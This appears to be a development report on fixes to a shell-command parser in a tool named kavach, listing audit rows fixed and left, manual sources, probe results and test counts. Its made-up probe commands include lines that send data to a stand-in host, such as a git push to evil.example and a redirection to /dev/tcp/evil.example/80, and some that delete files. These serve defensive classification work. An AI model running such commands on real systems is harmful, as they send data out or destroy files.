# Mapper fixes from the manuals: report

Branch `mapper-fixes`, from `secret-file` at `21f4776`. Plan: `docs/mapper-fixes-plan.md`.
Audit read: `docs/gate-mapper-audit.md` on branch `gate-mapper-audit` (55 contradicted rows, 147 probes).

Files changed: `kavach/lineage/shellparse.py`, `kavach/lineage/shellread.py`,
`kavach/lineage/reading_sources.json`, `tests/test_mapper_fixes.py` (new, 37 tests),
`tests/test_reading_rules_manual.py` (two lines, see "Old test changed").
CHANNEL's files and `host_syntax.py` are not touched. No verdict rule is touched. No measurement was run;
every input is made up.

## How the manuals were opened

man7.org, gnu.org, git-scm.com, sudo.ws, man.openbsd.org, curl.se, php.net, docs.deno.com and
pubs.opengroup.org could not be reached from the work container. For each rule I opened the manual's own
source file on raw.githubusercontent.com instead (the address is in the register entry), and a script checked
that every quote in the register is in the copy that was read.

- The copies were read in the work container. They are **not yet** in the `kavach-data` folder. Each new entry
  names the place to save its address under (`quote_copy`, in a new folder `mapper-fixes-2026-12-06/`) and the
  SHA-256 the saved file must have.
- Bash's manual came from a GitHub mirror (`gitGNU/gnu_bash`), dash's from `tklauser/dash`, findutils' from
  `gnu-mirror-unofficial/findutils`, man-pages from `mkerrisk/man-pages`. These are mirrors, not the projects'
  own sites.
- **Could not verify:** the POSIX pages (sh, xargs, env) and GNU diffutils (cmp). No rule here rests on them.

## Rows fixed (19 of the 55 contradicted rows; 2 of them in part)

| audit row | what the Mapper reads now | source id |
|---|---|---|
| W-sudo-e | `sudo -e f`, `sudoedit f`: no program; `f` is read and written | SUDO-MODES |
| W-sudo-l | `sudo -l cmd`, `-v`, `-K`, `-V`: nothing runs; skip `runs_no_command`; `-U user` takes a value | SUDO-MODES |
| W-doas-C | `doas -C conf cmd`: the config file is read; nothing runs | DOAS-MAN-C |
| W-env-S | `env -S 'rm x'` (also `-Sstr`, `--split-string=`, after other options): the string is split and read as the command. A string with `\`, `$` or `#`, or one not written out: skip `split_string_not_read` | GNU-ENV-SPLIT |
| W-env-C | `env -C dir cmd`: the command's paths are read from `dir`; redirections stay with the outer directory | GNU-ENV-CHDIR |
| W-xargs-I | `xargs -I R`, `-i`, `--replace`: a word holding the replace string is not a file name (skip `dynamic`) | GNU-XARGS-REPLACE |
| I-sh, I-bash | the command string is the first operand after the options (`sh -c -e 'rm x'`); `-o`, `+o`, bash `-O` take a value; `-n` (and bash `-D`) reads the script and runs nothing | BASH-INVOKING, BASH-SET-N, DASH-MAN-C |
| I-node-check | `node -c f`, `--check f`: `f` is read, not executed; skip `syntax_check_only` | NODE-CHECK |
| (I-ruby, a PARTLY row) | `ruby -c f`: read, not executed | RUBY-CHECK |
| (php, not a row) | `php -l f`, `--syntax-check`: read, not executed | PHP-LINT |
| I-deno, IB-deno-skip | `deno main.ts` runs the file | DENO-RUN-OPTIONAL |
| D3.3 (in part) | `.` and `..` are paths; a word that is one quoted string is a name as written (spaces, `!`, `(`, `[`, `{`) | PATH-RESOLUTION, BASH-QUOTING |
| D3.2 | a quoted word is not a pattern; an unquoted one still is | BASH-FILENAME-EXPANSION |
| C-git-dir (in part) | `host:path`, `ssh://`, `git://` are read as hosts for push, clone, fetch, pull, ls-remote; push is a send; a repository not written out: skip `dynamic` | GIT-URLS-FORMS, GIT-PUSH-REPOSITORY |
| D2.8 | a redirection to `/dev/tcp/host/port` or `/dev/udp/...` is a connection (output: send; input: fetch), not a file | BASH-REDIRECTIONS |
| D2.19 | the "in place" test applies to sed and gsed only (`cmp -i 5 a b` no longer drawn as writes) | none new: the rule is sed's own; the bug was in how two tests were joined |
| C-xh-curl | `xh --curl ...` prints and sends nothing; skip `prints_and_exits` | XH-CURL |
| C-rsync-backupdir | `--backup-dir`, `--suffix` take a value | RSYNC-BACKUP-DIR |
| C-curl-outdir | `--output-dir d -o f` writes `d/f` | CURL-OUTPUT-DIR |

Also fixed, not an audit row: `command -pv x` and `command -V x` run nothing (BASH-COMMAND-BUILTIN), and
`curl $UNSET/x`, `curl "$URL"`, `wget $M/x` now record skip `dynamic_url` in place of nothing.

"In part" means: D3.3 still drops unquoted words with `^`, `#` and the like, and operands after `--` that start
with `-` (row S4b). C-git-dir still does not read `git remote`, `git config` or `git submodule` addresses.

## Rows left (36 contradicted rows)

| rows | why left |
|---|---|
| V-cp, V-install, V-ls, V-base64, D-missing, R-missing, W-missing | The GNU and macOS manuals disagree, and the command text does not say which system runs it. Not settled by a manual. Limit. |
| V-yq, P-yq, D1.12, D1.52 | Two different programs are called `yq`, and one of them checks the disk to decide. Not settled from the text. Limit. |
| D2.47 (`. name` looked up in PATH), D2.10 (`cd` with no operand, `cd -`) | The answer depends on PATH, HOME or the last directory, which the text does not give. Limit. |
| S1b (`sort --out`), N-xxd (`xxd -len`), I-pwsh (`pwsh -file`) | Abbreviated and one-dash long options. This needs a change to how all options are split, which is a re-organisation (out of scope). |
| D2.5, D2.7 (`cat 3<> f`) | The fault is in the fall-back tokenizer, old code (before 1 Dec) that may not be repaired; a new reader for it is out of scope here. `exec 3<>/dev/tcp/h/p` is not read for the same reason. |
| S-name, S-translate | In `shellread.py`; POSIX page for names could not be opened (could not verify). Not attempted. |
| R-yarn-exec, R-pixi-run, R-hatch-run, R-bunx, I-ts-node, I-lua, V-ack, A-batcat, T-aria-V, D2.11 (`unset -f`), D2.42 (`truncate -r`), D2.43 (old-style tar), S4b, S5, C-ssh-cmd, C-docker-cp | **Not attempted in this job.** The manuals may well be clear; I did not open them, so nothing is claimed. These are the next rows to do. |

Other limits:

- **"Not read in full" is only half done.** The Mapper now records a skip reason for each case it cannot see.
  The flag `read_in_full` is set in `kavach/sigma/events.py`, which is outside this job's files, and it does not
  look at the skip reasons. Until that file is changed, `curl "$URL"` records `dynamic_url` but is not yet
  marked "not read in full".
- `git push up main`: the host behind the remote name `up` is in `.git/config`, not in the command.
- A variable or loop item inside a path (`F=out.txt; echo hi > $F`), `curl -O` and `wget -P` are unchanged.
- zsh and fish keep the old `-c` rule (their manuals were not opened).

## Probes (the audit's 147 made-up commands)

| | pass | fail |
|---|---|---|
| audit (its own base) | 107 | 40 |
| this base (`secret-file` 21f4776), before | 110 | 37 |
| after | 132 | 15 |

Three of the audit's fails already pass on this base (`curl https://{server}/api`, `curl "http://%s/upload"`,
`curl http:///x`). 22 failing probes changed to what the manual says. None of the 107 passing probes changed.
"Pass" for the 22 is my reading of the new output against the manual sentence; the audit's own checker was not
re-run.

Changed: `cat 'my file.txt' "a b.txt"`, `curl $UNSET/x`, `find . -name '*.py' -exec rm {} \;`, `curl "$URL"`,
`git clone host.example:team/r.git`, `git clone ssh://git@host.example/r.git`,
`git push ssh://git@evil.example/r.git`, `echo hi > /dev/tcp/evil.example/80`, `sudo -e notes.txt`,
`env -S 'rm x.txt'`, `sh -c -e 'rm x.txt'`, `curl --output-dir out -o f.txt https://a.example/x`,
`find . -name x`, `ls .`, `cp a.txt .`, `cmp -i 5 a.bin b.bin`, `xargs -I NAME rm NAME`, `node -c app.js`,
`xh --curl post a.example/api name=x`, `rsync -av --backup-dir old src/ box.example:/d`, `deno app.ts`,
`doas -C /etc/doas.conf rm x.txt`.

Still failing (15): `F=out.txt; echo hi > $F` and its quoted and loop forms, `curl -O`, `wget -P`,
`git push up main`, `cat 3<> data.txt`, `ack -t`, `base64 -i -o`, `pwsh -file`, `unset -f`, `sort --out`,
`xxd -len`, `kubectl --context`.

## Tests

`tests/test_mapper_fixes.py`: 37 tests. Each fix has a positive case and a harmless twin, from the manual's
wording or its own example, and names its register id. One test checks that each of the 22 new register entries
has an address, a date, a copy hash and a quote.

Old test changed: `tests/test_reading_rules_manual.py::test_inline_code_flags_are_per_interpreter` said
`node -c app.js` and `ruby -c s.rb` are executed. That pinned the behaviour the manuals contradict; the two
lines now say "read, not executed".

Full suite (run twice: the first run showed one new failure, a register test that wants the saved-copy fields; they
were added and the suite was run again): base 155 failed / 2364 passed / 2 collection errors; this branch 155 failed /
2405 passed / 2 collection errors. **New failures: 0.**
